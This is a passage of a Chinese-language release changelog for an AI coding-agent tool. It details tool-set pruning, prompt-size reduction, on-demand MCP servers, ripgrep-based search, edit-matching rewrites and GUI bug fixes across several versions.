- **首轮系统提示精简（纯去重，行为规则一条不删）**。针对"一句寒暄首轮输入 8000+ tokens"的量化排查：工具 JSON schema、工具使用指南、系统提示词三处存在大量同规则重复（如 edit_file 的 old_str 规则写了三遍、run_command 用途写了两遍、子代理数量/类型写了四遍）。本次按"参数事实只留 schema、操作策略只留系统提示词、snippet/guidelines 不重复"归位，并压缩 16 个工具的冗长描述。同口径实测（16 个 GUI 实际注册工具）：
  | 静态组成                             | 改前        | 改后        | 节省                          |
  | -------------------------------- | --------- | --------- | --------------------------- |
  | 工具 definitions（name+desc+schema） | 9,077 字节  | 8,309 字节  | -768（8.5%）                  |
  | 工具使用指南段                          | 2,375 字节  | 1,805 字节  | -570（24%）                   |
  | DEFAULT_SYSTEM_PROMPT            | 3,707 字节  | 3,502 字节  | -205（5.5%）                  |
  | **合计**                           | 15,159 字节 | 13,616 字节 | **-1,543 字节（约 450 tokens）** |
  工具参数名、类型、默认值、别名与全部行为约束均未变；few-shot 示例（防弱模型工具调用格式错误）本次未动。该部分属 Tier1 静态前缀，仅影响下一版本首次缓存。
- **验证**：workspace 全量测试、clippy、前端 tsc + vite build；GUI debug 构建通过。

## [CLI/GUI 1.0.410] - 2026-10-01

### Summary of changes

- **紧急修复 1.0.409 打开即闪退**。根因：409 在 Tauri setup 同步闭包里直接 `tokio::spawn` MCP 空闲回收任务，该处没有 Tokio reactor guard，启动即 panic（"there is no reactor running"）。拆分为 `LazyUserMcpHub::reap_loop`（async 循环）+ `spawn_reaper`（CLI/测试用），GUI 改为 `tauri::async_runtime::spawn`；顺带修正 `is_alive` 需要 `&mut self` 的锁写法。
- **ripgrep 搜索体系化（文件名/目录/相似文件全部走 rg，统一忽略规则）**，解决 409「只有内容搜索用 rg、文件名 glob 用 glob crate 全量遍历扫穿 node_modules/target」的割裂：
  - cncoder-tools 新增唯一忽略名单 `IGNORED_DIR_NAMES`（26 项：.git/node_modules/vendor/target/build/dist/.venv/**pycache**/.next 等），`rg --files --hidden` 配合单条 brace glob `!**/{...}/**` 统一过滤；用户 glob 在黑名单之后追加、不能复活黑名单目录。
  - search_files 文件名分支改用 rg 枚举（60s 超时、CREATE_NO_WINDOW、保留越界 canonicalize 校验、空/超 500 条三分支输出附引擎说明），无 rg 或失败回退原 glob 逻辑；list_directory 递归遇忽略目录剪枝并给 Notice；find_similar_files_deep 从 4 层手写 DFS 改为 rg 全量枚举 + 双向包含/19 扩展名白名单谓词，DFS 路径共用同一谓词。schema 补暴露 file_pattern（别名 include/glob）与 grep 参数。实测 `*.rs` 219 个文件、target/.git 污染为 0。
- **设置面板真实性审计修复**：
  - **扩展思考开关/深度不再被状态栏覆盖**：AppState 思考级别启动时从配置初始化（旧码硬编码 Medium，且每轮发消息无条件覆盖，导致设置页关闭思考/改深度下一轮被重置）；设置页改动即时同步运行时级别，状态栏手动切换同步落盘。
  - **努力级别（快速/标准/高级/超级）接入真实行为**：快速模式跳过自动代码审查（skip_review）；子代理并发度随级别热切换（快速 1 串行 / 标准 3 / 高级·超级 4 硬上限，SubagentManager 改 Arc<AtomicUsize> 支持 Arc 共享下热更新）。
  - **命令白名单 allowed_commands 热生效**：新增执行器白名单热更句柄，设置页修改与配置文件热重载均即时同步（旧实现仅启动读取、需重启）；空列表语义统一为"不限制"。
  - **飞书分区死按钮**：其保存调用的 `save_config` 后端命令并不存在（点击 reject 且未 catch）；字段本就经 set_config 即时持久化，已改为无操作占位。
  - **服务器设置**：补说明——host/port 仅对独立 cncoder-server 进程生效，GUI 不内置 HTTP 服务，避免误导。
- **auto_review 结果回写**：此前三维度审查真实执行但结果被 `let _ =` 丢弃。现以本轮 git 变更文件（porcelain，auto_commit 后回退最近一次提交 diff，非 git/空则全仓）为作用域，汇总为 Markdown 小结：CLI 直接打印，GUI 对话流新增「自动代码审查小结」卡片（默认展开、可折叠），并以 system 消息写入会话历史供后续轮次参考；新增 ReviewSummary 事件全链路（core/CLI/GUI 事件桥/前端转换层/渲染）。
- **Hooks 生命周期事件补齐触发点**：旧版 UI 暴露 13 个事件但过半永不触发。本版新增真实触发：SubagentStart/SubagentStop（审查/任务/并行子代理前后）、SessionStart/SessionStop（新建/恢复/切换会话，GUI 经插件 runtime fire-and-forget）、Stop 与 TaskCompleted（最终响应收尾）、Notification（等待审批时）、PostRewind（三类检查点/轮次回滚成功后）；仅 PreCheckpoint（Gate 语义，需检查点创建同步点）暂未接入，已在设置页明确标注。
- **验证**：cncoder-tools / cncoder-core / cncoder-gui debug 编译通过（409 闪退修复后 debug 版启动存活验证通过）；发布前完成 workspace 测试、clippy、前端 tsc + vite build。

## [CLI/GUI 1.0.409] - 2026-10-01

### Summary of changes

- **用户 MCP 全面按需化：冷启动 + 空闲自动停用，启用不再常驻 npx/node 子进程**。
  - 新增应用级 `LazyUserMcpHub`（cncoder-tools）：设置中「启用」的用户 stdio MCP（如 Tavily Search、Playwright）启动时**不再拉起进程**，工具定义从磁盘 schema 缓存（`~/.cncoder/mcp-schema-cache.json`）直接暴露给模型；模型首次调用 `mcp__{server}__{tool}` 时由执行器冷启动对应服务器（start+list_tools 30s 超时、40s 调用预算，错误信息剔除 Bearer 密钥，失败不 latch 可重试），后台回收任务每 20s 扫描，空闲 300s（可用 `CNCODER_MCP_IDLE_TIMEOUT_SECS` 调整，clamp 60..3600）或进程死亡自动停止注销，下次调用再次冷启动；应用关闭统一 `deactivate_all` 兜底，杜绝孤儿进程。
  - 启动/安装/启用时做一次性 schema 预热（拉起→list_tools→写缓存→立即停止），保证首轮对话就能看到工具；停用、卸载、reload、配置增删均与按需中枢全量同步。设置面板 MCP 行新增「按需·空闲 / 按需·运行中 / 已停用」徽标与蓝色空闲状态点，`get_mcp_server_status` 合并实时连接与空闲条目（工具数取磁盘缓存）。
  - 顺带修复 MCP 分发按 `server_name` 精确匹配的历史缺陷：客户端保存原始名（如 "Tavily Search"）而 mcp\__ 前缀里是规范化名（`Tavily_Search`），含空格/特殊字符的服务器此前实时分发永远命中不了；快/慢两条匹配路径统一改为规范化后比较。

- **搜索主用内置 ripgrep 15.2.0 并升级 `--json` 结构化输出**（对齐 Claude Code/Codex 内置 rg 的确定性检索路线）。
  - 安装包随附官方 15.2.0 `rg.exe`：Tauri NSIS 打入 `resources/bin/`，CLI zip 在 `cncoder.exe` 同级 `bin/` 布局；解析优先级 `CNCODER_RG_PATH` 环境变量 → exe 同级 `bin/rg` → 向上 4 级祖先 `resources/bin/rg`（同时覆盖安装态与开发态仓库根）→ PATH 系统 rg 兜底。
  - search_files 改用 `rg --json` 流解析（path/line_number/lines.text 与 error 消息），输出仍归一为 `相对路径:行号:内容`，规避路径含冒号、二进制文件等文本模式歧义；既有 `--max-count=50`、10M 文件大小、忽略 glob、非法正则自动降级字面量、100 行/50000 字符截断全部保留。
- **验证**：workspace `cargo test` 全绿（cncoder-tools 含新增 6 个按需中枢单测，0 失败），`cargo clippy -p cncoder-tools/cncoder-core/cncoder-gui --all-targets` 零警告，前端 tsc + vite build 通过；真实 `rg 15.2.0 --json` 命中解析已实测。

## [CLI/GUI 1.0.408] - 2026-10-01

### Summary of changes

- **新增可扩展插件体系：设置新增「插件」Tab，OpenViking（火山引擎开源上下文数据库）作为首个官方内置插件一键安装**。
  - 插件采用纯连接器形态：安装时把内置插件包（`.claude-plugin/plugin.json` + `mcp/servers.json` + `skills/openviking-memory/SKILL.md`）落盘到 `~/.cncoder/plugins/openviking/`，对接用户自有的远程或本地 OpenViking MCP 服务（默认 `http://127.0.0.1:1933/mcp`），内置代码不附带服务本体。
  - **按需懒连接（on-demand）**：插件声明 `x-cncoder-on-demand: true`，安装后、相关技能被加载前不建立任何 MCP 连接、工具 schema 也不进入模型上下文（未激活零工具零连接，不增加任何请求成本）；模型执行 `load_skill` 读取插件技能后才懒连接对应服务器（30s initialize+list_tools，不可达仅告警降级，不阻断任务），`mcp__openviking__*` 工具下一轮可用；会话结束/切换会话自动注销全部按需连接。
  - **设置体验**：官方目录卡片参数化（服务地址 + API Key），密钥以 Bearer 头保存在本地 servers.json、界面永不回显（仅显示「已保存」，留空保存保持原值）；一键安装、测试连接（10s 探活，错误信息剔除密钥）、启用/禁用、卸载齐备；另保留「高级安装」入口（本地目录 / Git URL，复用既有 install_plugin），为后续更多插件复用同一入口。
  - **宿主调和引擎**（GUI/CLI/headless/server 共享 core 实现）：扫描用户级与项目级插件声明，自动连接新增、断开已移除的插件 MCP；用户 `.mcp.json` 同名服务器优先且永不被插件调和断开；插件 JSON 损坏只 warn 跳过。内置工具数维持 13 + GUI 按需 3 不增减。
- **持久记忆增强：检索注入字符预算 + 任务完成自动沉淀（零额外 LLM 调用）**。
  - 召回改为按预算装填（默认 1500 字符，可配 `memory.recall_budget_chars`）：按 rank 从高到低，单条装不下剩余预算时截断标注「…[截断]」，预算耗尽即停，零命中返回空串不做"最近记忆"兜底（避免跨任务串味）；引用计数只统计实际注入条目。
  - 任务正常完成收尾时自动把现成最终回复复用为 Decision 记忆（标题取首行前 30 字、内容 ≤500 字），标题归一化（小写/折叠空白）后哈希指纹，24 小时内同指纹去重；纯闲聊轮次（本轮零工具调用）不沉淀，失败仅告警不影响任务结果；可在「设置 → 插件 → 本地持久记忆」开关（`memory.auto_capture`），界面同时展示记忆存储路径与条目数。
- **验证**：workspace `cargo test` 全绿（cncoder-core 2030 等，0 失败），`cargo clippy --workspace --all-targets` 零警告，`cargo fmt` 通过，前端 tsc + vite build 通过。

## [CLI/GUI 1.0.407] - 2026-10-01

### Summary of changes

- **重写 edit_file 匹配引擎，根除"old_str 明明正确却替换失败/误替换"（tools 执行器，净减约 870 行）**。
  - 根因：旧实现有两套重复的模糊匹配路径（精确分支内嵌缩进子串特殊处理 + 失败分支完整 fuzzy 逻辑），核心靠 `normalize_whitespace`（trim + 强制 ASCII 小写）和 `map_fuzzy_pos_to_original` 字节位置回射。回射器在中文等多字节字符、行内空白差异下会给出非字符边界或错位的区间，导致命中失败或替换位置错误；小写化的"大小写不敏感模糊匹配"还可能静默改错标识符（如 `adminPower` 命中 `adminpower`）；多行 fuzzy 替换会把文件 CRLF 悄悄归一为 LF。
  - 新实现为单一确定性流程的三级匹配：①逐字精确子串 → ②行尾容忍（按文件主流 EOL 匹配，写回保留原 LF/CRLF）→ ③整行空白容忍（按行比较、区分大小写，替换时逐行保留命中块原缩进）。多处命中用 `start_line` ±5 行窗口消歧或 `replace_all`，未命中错误压缩为可操作短文（含 start_line 附近内容预览），保留 `[过期提示]`、相似文件建议、读后改引导。参数别名（path/file_path/file、old_str/old_string 等）、原子写入、GBK/BOM 编码往返、指纹过期检测全部保留。
  - 测试契约更新：大小写不一致改为必须报错（防误替换）；CRLF 文件多行编辑后保持 CRLF；新增整行空白容忍（保留缩进）、窗口消歧、多字节安全等回归。
- **修复 list_directory 递归输出缺陷**：递归模式下嵌套条目此前只输出 basename（同名文件无法区分、模型拼不出真实路径），且每层递归都对全局结果重复排序。改为输出相对根目录路径 + 深度缩进、顶层一次排序（目录优先），新增递归相对路径回归测试。
- **清理死代码与面向人的历史叙述（不影响任何在线工具）**：删除 git\_*/create_pull_request 专用工具下线后永不可达的白名单分支与 `friendly_git_error`/`check_process_whitelist`、无调用方的 `mode_to_symbolic`、旧 fuzzy 三件套（normalize_whitespace/map_fuzzy_pos_to_original/collect_fuzzy_match_lines）及对应单测；registry.rs 删除空分区标记与大段 DEPRECATED 注释；顺手经 rustfmt 归一全 crate 格式。默认 13 个 + GUI 按需 3 个工具逐一盘点，确认无闲置工具。
  - **验证**：workspace `cargo check` 零警告；全量测试绿（cncoder-tools 315、cncoder-core 2021 等，0 失败）。

## [CLI/GUI 1.0.406] - 2026-09-30

### Summary of changes

- **修复（GUI·严重）：长任务（单轮事件超过 2000 条）时聊天区右侧出现"数不清的小圆点"、任务结束后仍残留**。
  - 根因：`useAgent` 事件流截断计数 `droppedEventCount` 误用增量累加 `setDroppedEventCount(d => d + dropped)`，而该值语义是"当前事件数组相对总流头部丢弃的条数"（应为绝对值 = 总事件数 − 2000 上限）。每次 rAF flush 都把累计截断量再加一遍，计数按 1+2+3+… 三角数爆炸：实测约 6600 事件时正确值 4600 被累加到 176 万（放大 384 倍）。ChatPanel 的事件切片起点 = 已处理数 − dropped，因此迅速恒为 0，最近 2000 条事件被**逐帧全量重复 append**，displayItems 从正常数百项膨胀到约 5 万项（数万个重复助手气泡/工具卡），流式期近似全量挂载即呈现为满屏密集小圆点；displayItems 只增不删，任务结束后残留依旧。该 bug 仅在单轮 >2000 事件时触发，短任务从不出现，故此前未被发现。
  - 修复：改为绝对值赋值，恒等不变式 `事件总数 = events.length + droppedEventCount` 始终成立；同规模事件流验证显示项从 49,538 降到 220、零重复。回归用例锁定"绝对值/恒零/增量累加"三种计数模式，防止再次退化。历史会话重建路径经真实 3.8 万事件会话验证健康（709 项、零键冲突），已残留的界面异常重启或切换会话即消失，会话数据无损坏。
- **修复（GUI）：任务输出最终结论后界面长时间停留在"思考中..."，疑似任务卡死**。
  - 根因：最终结论（InferenceComplete）输出后，后端串行执行多维度自动质量审查（安全性/性能/可维护性），每次审查是一次独立 LLM 调用，期间不流出任何 token/思考内容（可达 1~3 分钟），前端此前无任何审查阶段提示，底部只剩裸"思考中..."。
  - 修复：useAgent 新增 `activeReview` 状态（review_started 立即记录维度与序号、不经 rAF 延迟；review_completed/done/error/清空时复位），透传 dimension/score/issue_count 字段；该阶段底部状态改为明确的"正在自动审查：安全性（第 1 项），完成后自动结束…"，配色与普通思考中区分，中英文案齐备。
- **修复（GUI）：流式输出时整个聊天显示区抖动、画面不稳定**。三处叠加成因分别修复：
  - ① 渲染降频：此前 token 以约 60fps 到达，每帧都对**全部累积文本**重跑 preprocess + remark 解析 + 整树转换 + 全部代码块 Prism 全量高亮，长输出单帧远超 16ms 导致贴底跟随卡顿。MarkdownRenderer 新增 streaming 模式（50ms/约 20fps 节拍，最新文本先入 ref、节拍点才提交解析，结束当帧同步完整内容零尾差）；remark 插件改模块级常量、components 映射 useMemo 稳定引用、新增 memo 化 MarkdownBody 子树，非节拍点整棵 Markdown（含高亮）跳过重渲染。
  - ② 排版稳定：流式期间 `text-wrap: pretty` 会在每次文本变化时重新平衡整段断行点、已输出前行随之水平/垂直重排；改为流式期 `text-wrap: auto`、末块 margin-bottom 归零（结束后恢复 pretty）；流式光标从裸 span 独占匿名行改为高度恒定的 `.md-cursor-line` 块级尾行，末块在段落/列表/代码块/标题间切换时尾部不再跳变。
  - ③ 滚动跟随去竞争：原 scroll 监听不区分程序贴底与用户滚动，followOutput 自动跟随自身触发的 scroll 事件刷新了"惯性滚动"时间戳，下一帧 300ms 判定误停跟随 → 内容攒一大段再猛跳，形成"一窜一停"环路。新增程序滚动免疫窗口（150ms），所有程序跟随/钉底/定位写入前开窗，窗内 scroll 事件不刷新惯性判定；用户真实滚轮/触摸/键盘/拖拽仍由既有双保险识别。
- **完善：read_tool_result（截断结果恢复读取）功能补全**。
  - 1.0.405 注册补齐后，执行器侧仍停留在最小实现。本版完善行为契约与引导文案：①「未找到保留结果」失败文案从笼统提示升级为三条具体原因（压缩清理 / 64 条·32MB FIFO 淘汰 / 512KB 执行器截断阈值）+ 可操作恢复路径（run_command 重定向到文件再 read_file；read_file offset/limit 定位；重调原始工具）；②页码越界成功提示给出「共 N 页，最大页码 N-1，请改用 0..N-1 重试」，模型一次传对；③512KB 截断提示（cap_tool_output）补「保留部分可用 read_tool_result 分页读取；超出部分用 run_command 重定向到文件」双路径引导，与 agent 层「[完整结果已暂存...]」提示口径统一；④`is_cacheable_read_only` 名单收窄为注册表真实规范名（read_file/search_files/list_directory/read_tool_result，grep/glob/list_files/file_info 旧名条目经 resolve 改写后永不命中属死条件）；⑤别名链路补齐：`session_tool_result`（Reasonix 习惯名）经 `resolve_tool_name`/`tool_aliases`/`suggest_tool_names` 归一到 `read_tool_result`。
  - **测试**：新增 3 项执行器回归（分页读 36 字符单页、500 字符 200 字符/页三页契约、越界提示含最大页码、缺失 ID 的失败文案含恢复路径）。
- **清理：工具相关残留死代码与死条件彻底清除（不误伤：安全分类表与数据面历史回放表保留）**。
  - **整链移除「多文件原子编辑事务」机制**（v1.0.405 工具下线后从未接线，确认零生产调用方后删除）：cncoder-tools 的 `EditTransactionCallback` trait + `TransactionInfo` + `ToolContext.edit_transaction_callback` 字段（含 13 处 `: None` 初始化）；cncoder-core 的 `edit_transaction.rs` 整模块（594 行：`EditTransactionManager`/`EditTransactionCallbackWrapper`/`TransactionState`，从未在任何入口实例化）；registry.rs 中「未来恢复」的过期注释同步更新。
  - **修复 AgentMode 工具白名单旧名 bug（功能性缺陷，非纯清理）**：Plan/Compose/Review/Debug 四模式白名单仍用 `list_files`/`search`/`grep`/`glob`/`token_counter`/`run_tests`/`code_review` 等旧名与从未存在的工具名——门禁后到达的工具名是 resolve 改写后的规范名，旧名条目永不命中，导致这些模式下 `search_files`/`list_directory` 被误拦（Review 模式基本失去定位能力）。重写为现行规范名（read_file/list_directory/search_files/web_search/run_command/read_tool_result，按模式功能意图取舍），同步更新 2 项锁定旧名的测试。
  - **search_files 内容搜索路径旧名泄漏修复**：ripgrep 双实现（`execute_grep_with_ripgrep`/`execute_grep_fallback`）的 7 处结果/错误工具名仍报 `grep_search`（1.0.388 改名时遗漏）——模型调用 search_files 时 UI 工具卡片与统计会记到不存在的工具名下。统一改为 `search_files`。
  - **收窄死条件表**：partition.rs（`get_tool_target`/`is_write_tool` 旧名臂删除，门禁后仅 write_file/edit_file 可达写判断）；tool_cache.rs 默认 TTL/不缓存表（read/grep/glob/search_codebase/delete_file/execute/git\_* 等永不命中的键删除，补 read_tool_result TTL 与 edit_file 不缓存项）；headless.rs Fast 模式跳过表（count_lines/get_file_info/symbol_search 全为死名，检查块永不触发，整段删除）；CLI `CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC` 过滤列表清理 `list_ollama_models` 死名。
  - **有意保留（避免误伤）**：agent.rs `build_operation_request` 沙箱风险分类表保留 delete_file/multi_edit 等防御性臂（输入虽经 resolve 改写，但安全分类器漏映射即跳过检查，保守保留无害）；file_activity/MUTATING_TOOL_NAMES 等历史回放数据面分类表不动（旧会话重放仍会遇到旧工具名）。
  - **文档同步**：README「60+ 内置工具/Git 写操作/行级批量编辑/Repository Map」等过期特性描述更新为现行 13 核心 + 按需注册；ARCHITECTURE cncoder-tools 模块列表更新（hashline 已不存在）。
  - **验证**：workspace `cargo check` 零警告；全量测试绿（cncoder-core 2021 / cncoder-tools 316 含 3 项新增 / gui 28 / cli 46 / server 31 等，共 13000+ 断言 0 失败）。

## [CLI/GUI 1.0.405] - 2026-09-29

### Summary of changes

- **优化：内置工具集精简 + 断链修复——默认注册集结构换血：移除 delete_file/move_file（走 run_command），list_sessions/read_session_history 改 GUI 按需注册；同时补齐注册 4 个「有执行实现/提示引导但未注册」的工具（read_tool_result + check_command/list_background_commands/kill_background_command）。最终 CLI/server 默认 13 个，GUI 默认 13 + 会话 2 = 15 个。对齐「少而精、正交、可组合、按需加载」harness 原则**。
  - 背景：内置工具过多不等于能力强，反而让 agent 更笨、更慢、更不安全。对 13 个内置工具逐一做替代性对比分析后，确认 4 个工具明显可替代或「注册即必败」，予以下线/按需化；其余 9 个（read_file/write_file/edit_file/search_files/list_directory/run_command/web_search/todo_write/run_subagents_parallel）经分析判定为不可替代的核心正交集，保留。
  - **`delete_file` / `move_file` 下线（默认集减少 2）**：功能由 `run_command` 覆盖且更强——删除 `rm` / `Remove-Item`（含删目录、批量，专用 delete_file 仅能删单文件）、移动/重命名 `mv` / `Move-Item`。与此前 `copy_file` 下线口径一致（同一条 DEPRECATED 注释线）。安全面不降级：`run_command` 本就经同一权限引擎（白名单、危险命令检测、审批、沙箱路径检查）；模型习惯旧名（Delete/rm/remove_file/rename/move 及工具名 delete_file/move_file 本身）由 `types::resolve_tool_name` 统一改写到 `run_command`，配合「环境纠错」提示引导正确 shell 语法。**执行实现（execute_delete_file/execute_move_file）、inner dispatch 分支与 UndoAction 的 DeleteFile/MoveFile/CopyFile/CreateDirectory 变体及 capture/undo/redo 臂本版一并删除**（与约 60 个未注册死工具的执行体同批清理，不保留兜底——旧名改写到 run_command 后即正常路径，无需恢复旧处理器）；原 test_undo_delete_file 改写为 test_shell_delete_not_undone，记录「shell 删除不入撤销栈、撤销栈只覆盖 write_file/edit_file 族」的行为契约。
  - **`list_sessions` / `read_session_history` 改为按需注册**：两工具依赖 ToolContext.session_history_searcher，而 CLI/server/headless 入口注入 None——注册了也必然返回「会话历史搜索器未初始化」，属「注册即必败」空工具（与 R2.4-CLEANUP 移除的 check_code_health/编辑事务同类缺陷）。替代性分析：list_directory 只能列出 ~/.cncoder/sessions 目录名，给不出结构化元数据（标题/时间/消息条数）；read_file 直读会话 JSON 体积巨大（实测 600KB+）且无 scope/角色过滤/压缩感知的「工作视图」。故不以 ls/read_file 替代，而是收敛注册面：新增 `ToolRegistry::register_session_tools()`（幂等），仅 GUI 入口（实际接线 SessionStoreSearcher）在 `ToolRegistry::default()` 后调用；CLI/server 不再暴露这两个必败工具。子代理工具集同步：general 子代理移除 delete_file/move_file（run_command 已在集中）；readonly 子代理保留会话工具名（filter_tools 与注册表求交集，未注册入口自动过滤，GUI 入口仍可用，零行为变化）。
  - **Bugfix：补齐注册 4 个「提示可用但工具缺席」的工具**（同一类缺陷：执行分支或截断提示引导模型调用某工具，但该工具从未注册，execute() 的 registry 门禁在分支之前，调用必收 ToolNotFound）：
    - `read_tool_result`：工具输出被截断/压缩时按 tool_call_id 分页读取本地保留的完整结果；此前仅有执行实现，截断提示却引导模型调用不存在的工具，现注册（Low、可并行）。
    - `check_command` / `list_background_commands` / `kill_background_command`：`run_command` 的 schema 暴露 `run_in_background`/`timeout_to_background`，后台启动与超时转后台的成功提示（5 处）均写「使用 check_command 工具查询状态」，但三工具 v1.0.388 被有意移出注册表、改由 agent 内部看护器自动轮询/清理，模型侧提示与 execute() 死分支未同步——模型照做必然失败且易重试。现补注册（前两者只读 Low 可并行，kill 为 Medium 串行；执行分支零改动即恢复可达）。子代理工具集为显式白名单求交，三工具不额外暴露给子代理。
  - **保留项及理由（精简边界）**：`list_directory` 不替代为 ls/dir——[DIR]/[FILE] 统一格式 + 零参默认项目根 + 1500 条上限 + [SKIP] 容错，且与 search_files（内容/定位）正交，是了解项目结构的最低成本入口；`web_search` 不替代为 shell——内置 Bing→DuckDuckGo 降级与 HTML→文本化，shell 无法组合；`todo_write` 无 shell 等价且被进度跟踪逻辑依赖；`run_subagents_parallel` 为不可组合的编排原语（第二轮审核进一步改为按需注册，见下文）。
  - **其他同步**：`run_command` 描述与工具指南改写（文件删除/移动/复制走本工具，不再引用已下线的专用工具名）；`suggest_tool_names` 别名表（rm/rename/move 等 → run_command）；「环境纠错」提示不再建议已下线的 move_file/copy_file/delete_file。
  - **收尾清理（零行为变化）**：is_write_operation/extract_affected_files 删除约 15 个已下线工具名的不可达枚举臂（入口 resolve_tool_name 改名在前、registry 门禁在后，永不匹配）；删除不可达的 undo_edit execute() 特殊分支、execute_undo_edit 方法及其 2 项测试（`/undo` 斜杠命令走 `undo_last()` 公开方法，撤销栈本身与既有 undo 测试不受影响）；types.rs tool_aliases 删除以已死规范名为键的别名臂（仅权限规则匹配使用，入参均为门禁后规范名）；crates/config.toml 删除 delete_file/move_file/undo_edit 三条死权限项（后台三工具的既有权限项保留生效）；同步修正 registry.rs 注释与工具计数。
  - **验证**：cncoder-tools 全绿，cncoder-core 全绿（含修正计数后的 test_all_builtin_tools_registered / test_session_tools_on_demand：默认 13、GUI 按需 15），workspace `cargo check` 通过。
- **优化：内置工具深度精简审核（第二轮）——沿「少而精、正交、可组合、按需加载」对全部工具逐条做替代性对比，并经两个独立子代理交叉验证；默认注册集 13 → 12，GUI 按需面 12 + 3 = 15；另清理约 1.2 万行零引用死代码与一处「空广告」工具提示**。
  - **`run_subagents_parallel` 改为按需注册（默认集减少 1）**：审核发现该工具与上一轮会话工具属同一类「注册即必败」缺陷——真正执行在 agent 层 `SubagentManager`（agent.rs 拦截分派），tools crate 内只有「子代理管理器未初始化」失败存根；而 `set_subagent_manager` 全仓仅 GUI 一个调用点（provider 已配置时），CLI/server/headless 从未接线，却经 `registry.visible_to_llm()` 把工具 schema 下发给模型，模型调用必然失败。替代性对比结论：它是不可用 shell/文件工具组合替代的编排原语（合成自增任务 ID、预算 80% 上下文、分批/限流/汇总），故不下线能力，而是收敛注册面：新增幂等 `ToolRegistry::register_subagent_tools()`，GUI 启动路径在 SubagentManager 创建成功后注册、设置热更新重建 manager 后补注册（下一个会话的工具快照即生效）；CLI/server/headless 不再暴露必败工具（并行提示 PARALLEL_SUBAGENT_HINT 本就按 `manager.is_some()` 门控，无提示回归）。CLI 侧 `cncoder worker` 基建（subagent_worker.rs）保留，未来接线 manager 后调用同一注册方法即可恢复暴露。
  - **保留裁决（用户点名项的对比结论）**：`list_directory` 不以 `ls`/`dir` 替代——① 零审批（list_directory=Low 可并行自动执行；run_command=High，recommended 模式逐次审批且静态门不可降级）；② resolve_path 沙箱（非 full 模式根外绝对路径硬拒绝，shell 可逃逸）；③ 跨平台一套语义（Unix ls 默认不显点文件、Windows pwsh 输出表格）；④ 递归深度 32 防环、1500 条上限、8000 字符智能截断、[SKIP] 容错、零参默认项目根。`list_sessions`/`read_session_history` 不以 list_directory/read_file 替代——会话存于 `~/.cncoder/sessions/`（项目根外，默认沙箱不可达，只有 High 审批 shell 能逃逸），且需要标题/时间/消息条数元数据、messages/events 双账本（events 保留压缩前原文）、角色过滤、分页、跨会话 fallback、120K 截断。`read_tool_result`（进程内按 tool_call_id 索引的截断结果分页，文件 FS 无法表达）、`web_search`（Bing→DDG 降级 + HTML 清洗，curl 不可替代）、`todo_write`（agent 进度条权威数据源）、后台三工具（合成 ID + 进程树终止，shell kill 杀不净）均维持保留。
  - **清理零调用死代码**：① `SessionHistorySearcher::search_history` trait 方法及其 SessionStore 实现（跨会话关键词搜索，零调用点——回忆路径实际只走 read_history/list_sessions）、仅它使用的 collect_history_matches/make_history_snippet 辅助函数及 4 个专属测试一并删除，trait/字段文档中不存在的 `search_session_history` 工具名改为 `read_session_history`（旧名→新名的 resolve_tool_name 改写保留，指向存活工具）；② 删除孤儿文件 builtin_mcp.rs（约 960 行，内置 Memory/GitHub/SQLite MCP 早已下线，全仓仅剩注释引用，且 Cargo.toml 已无 rusqlite 挂回也编译不过）及 registry/lib/GUI 三处 REMOVED 残留注释；③ 经穷尽引用核查（模块路径 + 公开符号双维度 grep，排除自测试与文档）删除 13 个零外部代码引用的孤儿库模块：api_doc/batch/code_metrics/dep_analyzer/fuzzy/install/pdf/proj_struct/repo_map/snippet_manager/test_gen/tool_search/worktree（其对应模型工具——generate_api_doc/check_code_health/analyze_dependencies/read_pdf/repo_map/manage_snippets/test_gen 等此前已下线；GUI 的 skill/plugin/mcp 安装走 cncoder-plugins 的 MarketplaceClient，与 tools::install 无关），同步移除 lib.rs 的 mod 声明与 re-export。
  - **修复 `load_skill`「空广告」**：Skill 元数据注入提示引导模型「使用 `load_skill` 工具」，但该工具既未注册也无执行分支（模型调用必收工具不存在）；真实能力是 read_file 的 `skill://<name>` 虚拟文件系统（uri_resolver，由注入的 skill_loader 支撑）。提示文本与三处代码注释统一改为 `skill://` URI 表述。
  - **Schema 与配置对齐**：list_sessions schema 删除实现从未接收的 `offset` 参数（limit 默认值文案 20→10 对齐执行器）；read_session_history schema 补暴露执行器已实现但未声明的 `max_fallback_sessions`（跨会话回溯上限，默认 3）；crates/config.toml `[agent.tool_permissions]` 由 127 条收敛为 39 条真实可达工具（12 默认内置 + 3 GUI 按需 + 4 元工具 + 20 外部 MCP 示例），删除 47 个不可达工具名、32 个 resolve_tool_name 改写旧名、11 个内置 MCP 死项及本就不存在的 load_skill；该表为 `#[serde(default)]` 且值全为默认 "auto"，删行零行为影响。
  - **最终工具面**：CLI/server/headless 默认 12 个（8 核心 + read_tool_result + 后台三工具）；GUI 12 + 会话 2 + 子代理 1 = 15；另有 agent 层元工具 task/ask_user/list_available_tools/list_mcp_servers 4 个（不进注册表）。集成测试计数与规范名测试同步更新（默认 12、按需后 15）。
  - **验证**：cncoder-tools lib 313（删除的 13 个孤儿模块自带约 335 项自测试随之移除，648→313）+ 集成 53 全绿；cncoder-core lib 2035、集成 59 全绿（task 边界 2 项回归按 GUI 真实装配补 register_subagent_tools）；cncoder-plugins 181 全绿；cli/server/evals/sandbox/plugins 及 cncoder-gui `cargo check` 通过，零警告。
- **优化：第二轮删除安全复查 + 两个遗留点落地（CLI 子代理接线、web_fetch 恢复）——默认注册集 12 → 13**。
  - **近 2 万行删除的复查结论（双独立子代理交叉验证 + 人工核查）**：① Rust 面——14 个被删文件（builtin_mcp + 13 个孤儿模块）的模块路径与公开符号在全 workspace（含 tests/benches/examples/build.rs）零真实残留；`cncoder_core::batch::BatchExecutor` 是 core crate 自有独立实现，与已删 tools::batch 无关；CLI `--batch` 的 worktree 直接用 tokio::fs 建目录，不依赖已删 WorktreeManager；fuzzy 匹配能力以内联 `collect_fuzzy_match_lines` 存活。② 前端/非 Rust 面——FileTree.tsx 的 `invoke("delete_file")`/`invoke("rename_file")` 调用的是**独立存活的 Tauri 命令**（lib.rs:4458/4479 定义、invoke_handler 注册），与下线的同名模型工具不是同一主体，文件树删除/重命名功能正常；Editor/FileTree 中对 delete_file/move_file/copy_file 工具事件的归类分支用于**历史会话记录重放**，保留。③ 依赖面复查发现并清理 2 处死依赖：`pdf-extract`（pdf.rs 已删，生产零引用）从 cncoder-tools 依赖移除；`uuid` 仅 uri_resolver 的 2 个测试使用，由 [dependencies] 移至 [dev-dependencies]；其余依赖逐一核实存活（sha2→read_file 